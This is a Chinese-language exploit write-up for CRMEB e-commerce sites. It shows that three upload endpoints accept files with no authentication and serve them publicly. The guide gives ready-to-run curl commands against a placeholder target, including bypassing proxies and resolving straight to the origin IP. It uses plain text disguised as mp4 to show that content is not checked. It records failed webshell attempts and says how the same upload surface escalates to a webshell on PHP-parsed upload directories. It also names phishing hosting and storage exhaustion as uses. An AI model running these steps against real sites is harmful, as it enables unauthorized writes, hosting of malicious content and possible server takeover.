# CRMEB 用户域上传接口零鉴权 → 公共 /uploads 任意内容托管

## 一、结论（先看这个）

| 端点（同域） | 鉴权 | 落地目录 | 校验 | 匿名回读 |
|---|---|---|---|---|
| `POST /api/upload/image/file` | 无 | `/uploads/def/<YYYYMMDD>/<md5>.png` | 后缀白名单 jpg/jpeg/png/gif/bmp + finfo 真实内容 | 200，可匿名 GET |
| `POST /api/upload/certificate/file` | 无 | `/uploads/attach/<YYYYMMDD>/<md5>.png` | 同上 | 200，可匿名 GET |
| `POST /api/upload/video` | 无 | `/uploads/0/media/<YYYYMMDD>/<name>.mp4` | **仅 mp4/mov 后缀，无内容校验** | 200，可匿名 GET |

- 响应信封：`{"status":200,"message":"...","data":{"path|src":"https://<TARGET>/uploads/...","attachment_id":N}}`
- 写文件的同时在业务侧创建 attachment 记录（同一端点连发 4 次，`attachment_id` 依次 995/996/997/998），即匿名可污染附件表并占用存储。
- 回读 content-type 由后缀/存储侧决定（图片 image/png、mp4 为 video/mp4），内容与上传字节逐字节一致（md5 相同）。

## 二、前置条件

1. 目标为 CRMEB 系站点，且 `/api/upload/*` 路由直连可达（不走管理端鉴权中间件）。
2. 无需任何账号、Cookie、X-Token、Authorization。
3. multipart **字段名必须为 `file`**（与路由最后一段一致）；换成 `image`/`file[]` 等通常不落地。
4. 本机若有 HTTP 代理，必须 `curl --noproxy '*'`；必要时 `--resolve <域名>:443:<源站IP>` 直连，否则代理页/TLS EOF 会造成假阴性。

## 三、复现步骤

```bash
T=https://<TARGET>          # 换成目标域名
R="--resolve <TARGET>:443:<源站IP>"   # 直连源站时用；纯 DNS 可达可去掉

# 0) 造一张确定合法的 1x1 PNG（70B 左右）
python3 - <<'EOF'
import zlib,struct
def ch(t,d): return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
png=b'\x89PNG\r\n\x1a\n'+ch(b'IHDR',struct.pack('>IIBBBBB',1,1,8,6,0,0,0))+ch(b'IDAT',zlib.compress(b'\x00\xff\xff\xff\xff'))+ch(b'IEND',b'')
open('m.png','wb').write(png)
EOF
file m.png && md5sum m.png

# 1) 匿名图片上传
curl -sk --noproxy '*' $R -F 'file=@m.png;filename=m.png;type=image/png' "$T/api/upload/image/file"
#   → {"status":200,"message":"上传成功","data":{"path":"$T/uploads/def/20261111/<md5>.png"}}

# 2) 匿名回读（自证，必做）
curl -sk --noproxy '*' $R "$T/uploads/def/20261111/<md5>.png" -o got.png -D hdr.txt
md5sum got.png m.png            # 必须一致
grep -i content-type hdr.txt    # image/png

# 3) 匿名证书上传
curl -sk --noproxy '*' $R -F 'file=@m.png;filename=m.png' "$T/api/upload/certificate/file"
#   → .../uploads/attach/20261111/<md5>.png

# 4) 匿名视频上传 —— 纯文本冒充 mp4，验证"无内容校验"
printf 'ZHC_MARKER_%s\n' "$(date +%s)" > marker.txt
curl -sk --noproxy '*' $R -F 'file=@marker.txt;filename=probe.mp4;type=video/mp4' "$T/api/upload/video"
#   → {"status":200,"message":"success","data":{"src":"$T/uploads/0/media/20261111/....mp4","attachment_id":995}}

# 5) 回读该 mp4
curl -sk --noproxy '*' $R "$<上一步 src>" -o got.mp4 -D hdr2.txt
md5sum got.mp4 marker.txt       # 必须一致 → 说明落盘内容原样、无转码/无内容校验
```

## 四、判据

- 成立：① 上传 200 且 JSON `status:200`；② 返回的 URL 匿名 GET 为 200；③ 回读 md5 与上传文件一致；④ `/api/upload/video` 用非视频字节（纯文本 21B）仍 200 并给出 `attachment_id`。
- 连续上传两次应看到 `attachment_id` 递增（证明匿名写业务表，而非只落文件）。
- 注意：返回的文件名/哈希中间若出现异常拼接字符（日志污染），直接照抄响应里的 URL 去 GET，不要自己拼。

## 五、边界与常见失败原因（别重复踩）

| 现象 | 含义 / 处理 |
|---|---|
| `{"status":400,"message":"上传文件后缀不允许"}` | 图片/证书端点后缀白名单（jpg/png/gif/bmp）。`.php/.phtml/.pht/.phar/.jsp` 一律进不去 |
| `{"status":400,"message":"上传文件MIME类型不允许！"}` | finfo 真实内容校验：纯文本改名 .jpg 会被拒 |
| 上传成功但 GET 返回 HTML/源码原样 | /uploads 是静态服务，`.gif` 里塞 `<?php` 只回源码不执行（多语法文件路线已证死） |
| `GET /uploads/.../zz_noexist.php` → 404 且 body 是 nginx 自身错误页（564B、`nginx/1.24.0` 签名） | `/uploads` 不转发 fastcgi，**该站上传→RCE 路线不成立**，别继续试解析后缀 |
| 上传返回 200 但无 URL / 空 data | multipart 字段名不是 `file`，或走了 WAF 改写后的空包 |
| TLS EOF / 返回代理错误页 | 必须 `--noproxy '*'`（+ `--resolve`）直连 |
| `/mer/upload/*`、`/sys/file/upload` 返回 `{"status":400,"message":"请登录"}` 或 404 | 同类功能但挂了鉴权/不存在，不要当成同一漏洞 |

## 六、影响与升级方向

- 实锤：未授权写入公共 Web 根、任意内容匿名托管、存储耗尽、匿名占用 attachment 表（可作钓鱼载体/大文件投放/污染内容巡检）。
- 未实锤：代码执行（本目标 `/uploads` 纯静态 + 后缀白名单，双重阻断）。
- 若换到 `/uploads` 由 PHP-FPM 解析或 Apache 把 `.phtml` 交给 PHP 的站点，同一上传面可直接升级 webshell —— 判定方法即上表第 3/4 行。